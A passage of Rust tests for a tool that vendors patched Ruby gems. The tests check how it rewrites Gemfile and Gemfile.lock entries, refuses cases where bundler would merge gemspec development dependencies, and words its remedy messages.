            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_not_loaded");
        assert!(detail.contains("custom.lock"), "{detail}");
        assert!(
            detail.contains("remove the `lockfile` call from the Gemfile"),
            "{detail}"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join("Gemfile"))
                .await
                .unwrap(),
            gemfile
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            LOCK_DIRECT
        );
        assert!(!root.join(".socket/vendor").exists());
    }

    /// `BUNDLE_GEMFILE` naming the project's own Gemfile beside a `gems.rb`
    /// makes bundler load the Gemfile, so vendoring wires it as usual.
    #[tokio::test]
    async fn bundle_gemfile_naming_the_gemfile_overrides_a_gems_rb_twin() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::write(root.join("gems.rb"), GEMFILE_DIRECT)
            .await
            .unwrap();
        tokio::fs::create_dir_all(root.join(".bundle"))
            .await
            .unwrap();
        tokio::fs::write(
            root.join(".bundle/config"),
            "---\nBUNDLE_GEMFILE: \"Gemfile\"\n",
        )
        .await
        .unwrap();

        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            expected_lock_direct()
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join("gems.rb"))
                .await
                .unwrap(),
            GEMFILE_DIRECT
        );
    }

    /// #985: on bundler 2.7+ a `gemspec` development dependency on the gem
    /// merges into a vendored `gem` line after the directive, and bundler
    /// then rejects even its own lock for the path gem under frozen mode, so
    /// vendoring refuses before any write and names the remedy. A `gem`
    /// line before the directive, or bundler < 2.7, keeps the exact pin
    /// and vendors.
    #[tokio::test]
    async fn gemspec_dev_dependency_merge_refuses_before_any_write() {
        let gemfile = "source \"https://rubygems.org\"\n\ngemspec\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n";
        let lock = LOCK_DIRECT
            .replace(
                "  puma\n  rack (~> 3.1)\n",
                "  mylib!\n  puma\n  rack (~> 3.1, >= 3)\n",
            )
            .replace("2.5.22", "2.7.2");
        let spec = "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
                    s.add_development_dependency \"rack\", \">= 3\"\nend\n";
        let refusal = |outcome: &VendorOutcome| match outcome {
            VendorOutcome::Refused { code, detail } => Some((*code, detail.clone())),
            _ => None,
        };

        for extra in [None, Some("other.gemspec")] {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, &lock).await;
            tokio::fs::write(root.join("mylib.gemspec"), spec)
                .await
                .unwrap();
            if let Some(extra) = extra {
                // Two gemspecs, no `name:`: what bundler loads is unknown.
                tokio::fs::write(root.join(extra), spec).await.unwrap();
            }
            let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;
            let (code, detail) = refusal(&outcome).unwrap_or_else(|| panic!("{outcome:?}"));
            assert_eq!(code, "gemfile_declaration_not_editable");
            let want = if extra.is_some() {
                "cannot tell"
            } else {
                "above `gemspec`"
            };
            assert!(detail.contains(want), "{detail}");
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                lock
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
        }

        // The remedy: declared before the directive, the exact pin vendors.
        let before = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n\ngemspec\n";
        let (_tmp, root, installed, blobs, record) = fixture(
            before,
            &lock.replace("rack (~> 3.1, >= 3)", "rack (~> 3.1)"),
        )
        .await;
        tokio::fs::write(root.join("mylib.gemspec"), spec)
            .await
            .unwrap();
        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert!(wired.contains("\n  rack (= 3.2.6)!\n"), "{wired}");

        // Bundler < 2.7 never merges.
        let (_tmp, root, installed, blobs, record) =
            fixture(gemfile, &lock.replace("2.7.2", "2.6.9")).await;
        tokio::fs::write(root.join("mylib.gemspec"), spec)
            .await
            .unwrap();
        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
        let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert!(wired.contains("\n  rack (= 3.2.6)!\n"), "{wired}");
    }

    /// #2548: a gemspec that declares a development dependency through a
    /// loop, or in a call broken after `(`, may declare one on the gem, so
    /// vendoring refuses before any write (it used to read the gemspec as
    /// declaring none and wire a pair no frozen install accepts). The
    /// refusal names the remedy that needs no reading of the gemspec:
    /// with the `gem` line above `gemspec`, the same project vendors.
    #[tokio::test]
    async fn gemspec_dev_dependency_named_in_code_refuses_before_any_write() {
        let gemfile = "source \"https://rubygems.org\"\n\ngemspec\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n";
        let lock = LOCK_DIRECT
            .replace(
                "  puma\n  rack (~> 3.1)\n",
                "  mylib!\n  puma\n  rack (~> 3.1, >= 3)\n",
            )
            .replace("2.5.22", "2.7.2");
        let specs = [
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
             { \"rack\" => \">= 3\" }.each { |n, v| s.add_development_dependency n, v }\nend\n",
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
             %w[rack].each { |g| s.add_development_dependency g }\nend\n",
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  DEV.each do |name, reqs|\n    \
             s.add_development_dependency(name, *reqs)\n  end\nend\n",
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
             s.add_development_dependency(\n    \"rack\", \">= 3\"\n  )\nend\n",
        ];
        for spec in specs {
            let (_tmp, root, installed, blobs, record) = fixture(gemfile, &lock).await;
            tokio::fs::write(root.join("mylib.gemspec"), spec)
                .await
                .unwrap();
            let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;
            let VendorOutcome::Refused { code, detail } = &outcome else {
                panic!("{spec}: {outcome:?}");
            };
            assert_eq!(*code, "gemfile_declaration_not_editable", "{spec}");
            assert!(
                detail.contains("cannot tell") && detail.contains("above `gemspec`"),
                "{spec}: {detail}"
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                    .await
                    .unwrap(),
                lock
            );
            assert_eq!(
                tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                gemfile
            );
            assert!(!root.join(".socket/vendor").exists(), "{spec}");
        }

        // The remedy the refusal names, over the same gemspecs.
        let before = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n\ngemspec\n";
        for spec in specs {
            let (_tmp, root, installed, blobs, record) = fixture(
                before,
                &lock.replace("rack (~> 3.1, >= 3)", "rack (~> 3.1)"),
            )
            .await;
            tokio::fs::write(root.join("mylib.gemspec"), spec)
                .await
                .unwrap();
            let (result, _entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{spec}: vendor failed: {:?}", result.error);
            let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();
            assert!(wired.contains("\n  rack (= 3.2.6)!\n"), "{wired}");
        }

        // A transitive gem: `DEPENDENCIES` does not list it, so no gemspec
        // declares a development dependency on it, and the managed block
        // below `gemspec` merges with nothing.
        let transitive = "source \"https://rubygems.org\"\n\ngemspec\n\ngem \"puma\"\n";
        let transitive_lock = LOCK_TRANSITIVE
            .replace("  puma\n", "  mylib!\n  puma\n")
            .replace("2.5.22", "2.7.2");
        for spec in specs {
            let (_tmp, root, installed, blobs, record) =
                fixture(transitive, &transitive_lock).await;
            tokio::fs::write(root.join("mylib.gemspec"), spec)
                .await
                .unwrap();
            let (result, _entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(result.success, "{spec}: vendor failed: {:?}", result.error);
            let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();
            assert!(wired.contains("\n  rack (= 3.2.6)!\n"), "{wired}");
        }

        // A patch update of that vendored transitive gem (a new uuid for
        // the same version) keeps the requirement the pair has: the lock
        // entry is the backend's own `rack (= 3.2.6)!` now, and the update
        // is not refused for a gemspec that cannot be read.
        let (_tmp, root, installed, blobs, record) = fixture(transitive, &transitive_lock).await;
        tokio::fs::write(root.join("mylib.gemspec"), specs[1])
            .await
            .unwrap();
        let (first, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(first.success, "vendor failed: {:?}", first.error);
        let mut update = record.clone();
        update.uuid = UUID2.to_string();
        let (second, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &update, false).await);
        assert!(second.success, "patch update failed: {:?}", second.error);
        let rewired = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        assert!(
            rewired.contains(UUID2) && !rewired.contains(UUID),
            "{rewired}"
        );

        // A gem the Gemfile itself pins to the vendored requirement, as
        // the lock bundler wrote says: the pin changes nothing a
        // development dependency merges with.
        let pinned = gemfile.replace("\"~> 3.1\"", "\"3.2.6\"");
        let pinned_lock = lock.replace("rack (~> 3.1, >= 3)", "rack (= 3.2.6)");
        let (_tmp, root, installed, blobs, record) = fixture(&pinned, &pinned_lock).await;
        tokio::fs::write(root.join("mylib.gemspec"), specs[1])
            .await
            .unwrap();
        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);

        // A gemspec whose unreadable call names another gem is no reason
        // to refuse.
        let (_tmp, root, installed, blobs, record) = fixture(
            gemfile,
            &lock.replace("rack (~> 3.1, >= 3)", "rack (~> 3.1)"),
        )
        .await;
        tokio::fs::write(
            root.join("mylib.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
             s.add_development_dependency(\n    \"rake\", RAKE\n  )\nend\n",
        )
        .await
        .unwrap();
        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);
    }

    /// #2644: a development dependency the gemspec's own text does not
    /// state (declared in a file the gemspec loads, or pushed onto
    /// `dependencies`) reads as none, yet bundler merges it, and the lock
    /// bundler wrote says so: its `DEPENDENCIES` entry states a requirement
    /// the Gemfile's line does not. Vendoring refuses before any write and
    /// names the remedy (it used to wire a pair no frozen install accepts).
    #[tokio::test]
    async fn gemspec_dev_dependency_only_the_lock_shows_refuses_before_any_write() {
        const LOADED: &str = "require_relative \"dev_deps\"\nGem::Specification.new do |s|\n  \
                              s.name = \"mylib\"\n  DevDeps.add(s)\nend\n";
        const EVALED: &str = "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
                              eval File.read(File.join(__dir__, \"deps.rb\"))\nend\n";
        const PUSHED: &str = "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
                              s.dependencies << Gem::Dependency.new(\"rack\", \"~> 3.0\", :development)\nend\n";
        let gemfile = |rack: &str| {
            format!("source \"https://rubygems.org\"\n\ngemspec\n\ngem \"puma\"\n{rack}\n")
        };
        let lock = |entry: &str| {
            LOCK_DIRECT
                .replace(
                    "  puma\n  rack (~> 3.1)\n",
                    &format!("  mylib!\n  puma\n  {entry}\n"),
                )
                .replace("2.5.22", "2.7.2")
        };
        // (gemspec, the Gemfile's line, bundler's entry, the vendored lock
        // entry bundler would want)
        let merged = [
            (
                LOADED,
                "gem \"rack\", \"~> 3.1\"",
                "rack (~> 3.1, ~> 3.0)",
                "rack (~> 3.0, = 3.2.6)!",
            ),
            (
                LOADED,
                "gem \"rack\", \"~> 3.1\"",
                "rack (~> 3.1, >= 0)",
                "rack (>= 0, = 3.2.6)!",
            ),
            (
                EVALED,
                "gem \"rack\", \"3.2.6\"",
                "rack (~> 3.0, = 3.2.6)",
                "rack (~> 3.0, = 3.2.6)!",
            ),
            (
                PUSHED,
                "gem 'rack', '3.2.6' # pinned",
                "rack (~> 3.0, = 3.2.6)",
                "rack (~> 3.0, = 3.2.6)!",
            ),
            (
                PUSHED,
                "gem \"rack\"",
                "rack (~> 3.0, >= 0)",
                "rack (~> 3.0, = 3.2.6)!",
            ),
            (
                LOADED,
                "gem \"rack\", [\">= 3.1\", \"< 4\"], require: false",
                "rack (>= 3.1, >= 3, < 4)",
                "rack (>= 3, = 3.2.6)!",
            ),
        ];
        for (spec, rack, entry, wanted) in merged {
            for crlf in [false, true] {
                let eol = |text: String| match crlf {
                    true => text.replace('\n', "\r\n"),
                    false => text,
                };
                let (gemfile, lock) = (eol(gemfile(rack)), eol(lock(entry)));
                let (_tmp, root, installed, blobs, record) = fixture(&gemfile, &lock).await;
                tokio::fs::write(root.join("mylib.gemspec"), spec)
                    .await
                    .unwrap();
                let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;
                let VendorOutcome::Refused { code, detail } = &outcome else {
                    panic!("{rack} / {entry} (crlf: {crlf}): {outcome:?}");
                };
                assert_eq!(*code, "gemfile_declaration_not_editable", "{rack}");
                assert!(
                    detail.contains(&format!("`{entry}`"))
                        && detail.contains(&format!("`{wanted}`"))
                        && detail.contains("above `gemspec`"),
                    "{rack} / {entry}: {detail}"
                );
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                        .await
                        .unwrap(),
                    lock
                );
                assert_eq!(
                    tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap(),
                    gemfile
                );
                assert!(!root.join(".socket/vendor").exists(), "{rack}");
            }
        }

        // Nothing the lock shows as merged is refused.
        let above = "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"~> 3.1\"\n\ngemspec\n";
        let vendored = [
            // The remedy: the `gem` line above `gemspec`.
            (above.to_string(), lock("rack (~> 3.1)")),
            // The entry states what the line states (a development
            // dependency with that same requirement leaves no trace).
            (gemfile("gem \"rack\", \"~> 3.1\""), lock("rack (~> 3.1)")),
            (gemfile("gem \"rack\""), lock("rack")),
            (
                gemfile("gem \"rack\", \">= 3.1\", \"< 4\""),
                lock("rack (>= 3.1, < 4)"),
            ),
            (
                gemfile("gem \"rack\", \">= 3.2.0-rc1\""),
                lock("rack (>= 3.2.0.pre.rc1)"),
            ),
            // A lock that is behind the Gemfile, with no more requirements
            // than the line states, shows no merge.
            (gemfile("gem \"rack\", \"~> 3.2\""), lock("rack (~> 3.1)")),
            // A requirement that is a constant is not compared.
            (
                gemfile("gem \"rack\", Rack::REQS, require: false"),
                lock("rack (~> 3.1, >= 0)"),
            ),
            // Bundler < 2.7 never merges.
            (
                gemfile("gem \"rack\", \"~> 3.1\""),
                lock("rack (~> 3.1, ~> 3.0)").replace("2.7.2", "2.6.9"),
            ),
        ];
        for (gemfile, lock) in vendored {
            let (_tmp, root, installed, blobs, record) = fixture(&gemfile, &lock).await;
            tokio::fs::write(root.join("mylib.gemspec"), LOADED)
                .await
                .unwrap();
            let (result, _entry, _w) =
                unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
            assert!(
                result.success,
                "{gemfile}\n{lock}\nvendor failed: {:?}",
                result.error
            );
            let wired = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap();
            assert!(wired.contains("\n  rack (= 3.2.6)!\n"), "{wired}");
        }

        // A development dependency on exactly the vendored version, which
        // the gemspec's text states, merges into the pin without changing
        // it: vendored, as before.
        let (exact, exact_lock) = (
            gemfile("gem \"rack\", \"~> 3.1\""),
            lock("rack (~> 3.1, = 3.2.6)"),
        );
        let (_tmp, root, installed, blobs, record) = fixture(&exact, &exact_lock).await;
        tokio::fs::write(
            root.join("mylib.gemspec"),
            "Gem::Specification.new do |s|\n  s.name = \"mylib\"\n  \
             s.add_development_dependency \"rack\", \"3.2.6\"\nend\n",
        )
        .await
        .unwrap();
        let (result, _entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);

        // A lock behind the Gemfile that states more requirements than the
        // `gem` line may hold a merge: refused, with `bundle lock` as the
        // first way out.
        let (gemfile, lock) = (
            gemfile("gem \"rack\", \"~> 3.2\""),
            lock("rack (~> 3.1, >= 3)"),
        );
        let (_tmp, root, installed, blobs, record) = fixture(&gemfile, &lock).await;
        tokio::fs::write(root.join("mylib.gemspec"), LOADED)
            .await
            .unwrap();
        let outcome = run_vendor(&root, &blobs, &installed, &record, false).await;
        let VendorOutcome::Refused { code, detail } = &outcome else {
            panic!("{outcome:?}");
        };
        assert_eq!(*code, "gemfile_declaration_not_editable");
        assert!(
            detail.contains("`rack (~> 3.1, >= 3)`")
                && detail.contains("behind the Gemfile")
                && detail.contains("run `bundle lock` and re-run")
                && detail.contains("above `gemspec`"),
            "{detail}"
        );
        assert_eq!(
            tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
                .await
                .unwrap(),
            lock
        );
        assert!(!root.join(".socket/vendor").exists());
    }

    #[test]
    fn the_lock_rules_out_a_merge_for_an_unlisted_or_already_exact_dependency() {
        let lock = |deps: &str| {
            format!(
                "GEM\n  specs:\n    rack (3.2.6)\n\nDEPENDENCIES\n{deps}\nBUNDLED WITH\n   2.7.2\n"
            )
        };
        for (deps, want) in [
            ("  mylib!\n  puma\n", true),
            ("  rack (= 3.2.6)\n", true),
            ("  rack (= 3.2.6)!\n", false),
            ("  rack\n", false),
            ("  rack!\n", false),
            ("  rack (~> 3.1)\n", false),
            ("  rack (>= 3, = 3.2.6)!\n", false),
            ("  rack (= 3.2.5)\n", false),
            ("  rack-test (= 3.2.6)\n", true),
        ] {
            assert_eq!(
                lock_rules_out_a_merge(&lock(deps), "rack", "3.2.6"),
                want,
                "{deps}"
            );
            assert_eq!(
                lock_rules_out_a_merge(&lock(deps).replace('\n', "\r\n"), "rack", "3.2.6"),
                want,
                "{deps} CRLF"
            );
        }
        // A spec of the same name in a source section is no dependency entry.
        assert!(lock_rules_out_a_merge(
            "GEM\n  rack (~> 3.1)\n\nDEPENDENCIES\n  puma\n",
            "rack",
            "3.2.6"
        ));
    }

    #[tokio::test]
    async fn test_direct_dep_happy_path() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "vendor failed: {:?}", result.error);

        // Copy patched + gemspec materialized; installed dir untouched.
        let copy = root.join(copy_rel());
        assert_eq!(
            tokio::fs::read(copy.join("lib/rack.rb")).await.unwrap(),
            PATCHED
        );
        assert_eq!(
            tokio::fs::read_to_string(copy.join("rack.gemspec"))
                .await
                .unwrap(),
            GEMSPEC,
            "stub gemspec copied in as <name>.gemspec"
        );
        assert_eq!(
            tokio::fs::read(installed.join("lib/rack.rb"))
                .await
                .unwrap(),
            PRISTINE
        );

        // Gemfile: line rewritten in place, double quotes preserved.
        let gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        assert_eq!(
            gemfile,
            format!(
                "source \"https://rubygems.org\"\n\ngem \"puma\"\ngem \"rack\", \"3.2.6\", path: \"{}\"\n",
                copy_rel()
            )
        );

        // Lock: the exact bundler-canonical pair-edit form (PATH before GEM,
        // bare relative remote, spec block moved with its sublines, exact-pin
        // `!` dependency, PLATFORMS/BUNDLED WITH byte-preserved).
        let lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert_eq!(lock, expected_lock_direct());

        // Marker present in the uuid dir.
        let marker = tokio::fs::read_to_string(
            root.join(format!(".socket/vendor/gem/{UUID}/{VENDOR_MARKER_FILE}")),
        )
        .await
        .unwrap();
        assert!(marker.contains(UUID));
        assert!(marker.contains("\"ecosystem\": \"gem\""));

        // Ledger entry: artifact + both wiring records with verbatim text.
        let entry = entry.expect("success must carry a ledger entry");
        assert_eq!(entry.ecosystem, "gem");
        assert_eq!(entry.base_purl, PURL);
        assert_eq!(entry.artifact.path, copy_rel());
        assert_eq!(entry.wiring.len(), 2);
        let gf = &entry.wiring[0];
        assert_eq!(gf.file, GEMFILE);
        assert_eq!(gf.kind, GEMFILE_WIRING_KIND);
        assert_eq!(gf.action, WiringAction::Rewritten);
        assert_eq!(gf.key.as_deref(), Some("rack"));
        assert_eq!(
            gf.original.as_ref().unwrap(),
            &Value::String("gem \"rack\", \"~> 3.1\"".to_string())
        );
        let lk = &entry.wiring[1];
        assert_eq!(lk.file, GEMFILE_LOCK);
        assert_eq!(lk.kind, LOCK_WIRING_KIND);
        assert_eq!(lk.action, WiringAction::Rewritten);
        let orig = lk.original.as_ref().unwrap().as_array().unwrap();
        assert_eq!(
            orig,
            &vec![
                Value::String("    rack (3.2.6)".to_string()),
                Value::String("      base64 (>= 0.1.0)".to_string()),
                Value::String("  rack (~> 3.1)".to_string()),
            ],
            "spec block + old DEPENDENCIES line recorded verbatim"
        );
        let new = lk.new.as_ref().unwrap().as_array().unwrap();
        assert_eq!(
            new.last().unwrap(),
            &Value::String("  rack (= 3.2.6)!".to_string())
        );
    }

    #[tokio::test]
    async fn test_single_quote_style_preserved() {
        let gemfile = "source 'https://rubygems.org'\n\ngem 'rack', '~> 3.1'\n";
        let lock = LOCK_DIRECT
            .replace("  puma\n", "")
            .replace("    puma (6.4.2)\n      nio4r (~> 2.0)\n", "");
        let (_tmp, root, installed, blobs, record) = fixture(gemfile, &lock).await;

        let (result, _e, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);
        let new_gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        assert!(
            new_gemfile.contains(&format!("gem 'rack', '3.2.6', path: '{}'", copy_rel())),
            "single-quote style preserved: {new_gemfile}"
        );
    }

    #[tokio::test]
    async fn test_transitive_appends_managed_block_and_sorted_dep() {
        let (_tmp, root, installed, blobs, record) =
            fixture(GEMFILE_TRANSITIVE, LOCK_TRANSITIVE).await;

        let (result, entry, _w) =
            unwrap_done(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert!(result.success, "{:?}", result.error);

        let gemfile = tokio::fs::read_to_string(root.join(GEMFILE)).await.unwrap();
        assert_eq!(
            gemfile,
            format!(
                "source \"https://rubygems.org\"\n\ngem \"puma\"\n{MANAGED_OPEN}\ngem \"rack\", \"3.2.6\", path: \"{}\", require: false\n{MANAGED_CLOSE}\n",
                copy_rel()
            )
        );

        // DEPENDENCIES gains the pin in sorted position (after puma).
        let lock = tokio::fs::read_to_string(root.join(GEMFILE_LOCK))
            .await
            .unwrap();
        assert!(
            lock.contains("DEPENDENCIES\n  puma\n  rack (= 3.2.6)!\n"),
            "sorted insert: {lock}"
        );

        let entry = entry.unwrap();
        assert_eq!(entry.wiring[0].action, WiringAction::Added);
        assert!(entry.wiring[0].original.is_none());
        // No old DEPENDENCIES line recorded → revert deletes the added one.
        let orig = entry.wiring[1]
            .original
            .as_ref()
            .unwrap()
            .as_array()
            .unwrap();
        assert!(
            orig.iter().all(|l| l.as_str().unwrap().starts_with("    ")),
            "transitive: only the spec block is recorded: {orig:?}"
        );
    }

    #[tokio::test]
    async fn test_refuses_missing_gemfile() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::remove_file(root.join(GEMFILE)).await.unwrap();

        let (code, _d) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "gemfile_missing");
        assert!(!root.join(".socket").exists(), "refusal must write nothing");
    }

    #[tokio::test]
    async fn test_refuses_missing_lock() {
        let (_tmp, root, installed, blobs, record) = fixture(GEMFILE_DIRECT, LOCK_DIRECT).await;
        tokio::fs::remove_file(root.join(GEMFILE_LOCK))
            .await
            .unwrap();

        let (code, _d) =
            unwrap_refused(run_vendor(&root, &blobs, &installed, &record, false).await);
        assert_eq!(code, "vendor_lockfile_missing");
        assert!(!root.join(".socket").exists());
    }

    /// The required-attribute heuristic ([`gemspec_missing_required_attrs`]):
    /// flag ONLY what real rubygems hard-fails on (empirically verified
    /// against rubygems 3.3/3.5/3.6, see the fn doc) — a stub rubygems
    /// tolerates must always pass, whatever its spelling.
    #[test]
    fn required_attrs_heuristic() {
        // The defective served shape: no summary, no authors.
        assert_eq!(
            gemspec_missing_required_attrs(
                "Gem::Specification.new do |s|\n  s.name = \"rack\".freeze\n  s.version = \"3.2.6\".freeze\n  s.require_paths = [\"lib\".freeze]\nend\n"
            ),
            vec!["summary", "authors"]
        );
        // A real converter/to_ruby stub: `.freeze`-d scalar + array. Valid.
        assert_eq!(
            gemspec_missing_required_attrs(
                "Gem::Specification.new do |s|\n  s.summary = \"web server interface\".freeze\n  s.authors = [\"A. Person\".freeze, \"B. Person\".freeze]\nend\n"
            ),
            Vec::<&str>::new()
        );
        // Alternate spellings a valid stub may use: another block variable,
        // no space around `=`, the singular `author =` alias, %w arrays.
        assert_eq!(
            gemspec_missing_required_attrs(
                "Gem::Specification.new do |spec|\n  spec.summary=\"x\"\n  spec.author = \"A. Person\"\nend\n"
            ),
            Vec::<&str>::new()
        );
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = \"x\"\ns.authors = %w[alice bob]\n"),
            Vec::<&str>::new()
        );
        // A `#` inside a string literal is CONTENT, not a comment — this
        // valid stub must never be judged missing (scanning raw lines,
        // anchored to the line start, instead of comment-stripping).
        assert_eq!(
            gemspec_missing_required_attrs(
                "s.summary = \"#1 Ruby web server\".freeze\ns.authors = [\"D. #2 Person\".freeze]\n"
            ),
            Vec::<&str>::new()
        );
        // One present, one absent → only the absent one is named.
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = \"x\".freeze\n"),
            vec!["authors"]
        );
        // Rubygems TOLERATES nil/empty summary (the writer coerces; empty is
        // a warning) and an empty-STRING author ([""] keeps its String), so
        // none of these flag.
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = \"\".freeze\ns.authors = [\"\"]\n"),
            Vec::<&str>::new()
        );
        assert_eq!(
            gemspec_missing_required_attrs("s.summary = nil\ns.authors = [\"a\"]\n"),
            Vec::<&str>::new()
        );
        // Rubygems HARD-FAILS an authors list with no String elements
        // (`authors may not be empty`): [], nil, [nil], %w[] all flag.
        for empty_authors in ["[]", "[].freeze", "nil", "[nil]", "%w[]", "%W()"] {
            assert_eq!(
                gemspec_missing_required_attrs(&format!(
                    "s.summary = \"x\"\ns.authors = {empty_authors}\n"
                )),
                vec!["authors"],
                "authors = {empty_authors} must flag"
            );
        }
        // Commented-out assignments, `==` comparisons, and mid-line mentions
        // are not assignments.
        assert_eq!(
            gemspec_missing_required_attrs(
                "# s.summary = \"x\"\nraise if s.authors == [\"x\"]\nfoo(s.summary = \"x\")\n"
            ),
            vec!["summary", "authors"]
        );
        // Longer identifiers are not the attribute (`.authors` != `.author`).
        assert_eq!(
            gemspec_missing_required_attrs("s.summary_text = \"x\"\ns.author_email = \"x\"\n"),
            vec!["summary", "authors"]
        );
    }

    /// #2091: the remedy of an indented declaration names only ways out
    /// that work for the block it sits in, and spells the `group:` option
    /// only where one option means the same as the block.
    #[test]
    fn indented_declaration_remedy_fits_the_enclosing_block() {
        let remedy = |gemfile: &str| {
            let at = gemfile.find("gem \"rack\"").unwrap();
            let line_start = gemfile[..at].rfind('\n').map_or(0, |i| i + 1);
            indented_declaration_remedy(gemfile, line_start, "rack")
        };
        let hosted_too = ", or leave rack to hosted mode (`--mode hosted`)";
        for (gemfile, top_level) in [
            (
                "group :test do\n  gem \"rack\", \"~> 3.1\", require: false\nend\n",
                "move it to the top level with the option `group: :test`",
            ),
            // CRLF, a comment and a sibling between the header and the gem.
            (
                "group :test do\r\n  gem \"puma\"\r\n\r\n  # web\r\n  gem \"rack\"\r\nend\r\n",
                "move it to the top level with the option `group: :test`",
            ),
            (
                "group :development, :test do\n\tgem \"rack\"\nend\n",
                "move it to the top level with the option `group: [:development, :test]`",
            ),
            (
                "group(:test) do\n  gem \"rack\"\nend\n",
                "move it to the top level with the option `group: :test`",
            ),
            // No single option is sure to mean the same as these.
            (
                "group :test, optional: true do\n  gem \"rack\"\nend\n",
                "move it to the top level",
            ),
            (
                "group \"test\" do\n  gem \"rack\"\nend\n",
                "move it to the top level",
            ),
            (
                "platforms :mri do\n  gem \"rack\"\nend\n",
                "move it to the top level",
            ),
            (
                "if ENV[\"CI\"]\n  gem \"rack\"\nend\n",
                "move it to the top level",
            ),
            // Two blocks are open, however the inner one is indented.
            (
                "group :test do\nplatforms :mri do\n  gem \"rack\"\nend\nend\n",
                "move it to the top level",
            ),
            (
                "platforms :mri do\n  group :test do\n    gem \"rack\"\n  end\nend\n",
                "move it to the top level",
            ),
            // A closed block above is not the one around the gem.
            (
                "group :test do\n  gem \"puma\"\nend\n  gem \"rack\"\n",
                "write it without indentation",
            ),
        ] {
            assert_eq!(
                remedy(gemfile),
                format!("{top_level}{hosted_too}"),
                "{gemfile:?}"
            );
        }
        // Hosted mode refuses a gem inside a source-selecting block too
        // (`redirect_gem_source_option`), so it is never named there.
        for gemfile in [
            "source \"https://gems.example\" do\n  gem \"rack\"\nend\n",
            "git \"https://git.example/rack.git\" do\n  gem \"rack\"\nend\n",
            "group :test do\n  source \"https://gems.example\" do\n    gem \"rack\"\n  end\nend\n",
        ] {
            assert_eq!(
                remedy(gemfile),
                "patch rack with `--mode agent`",
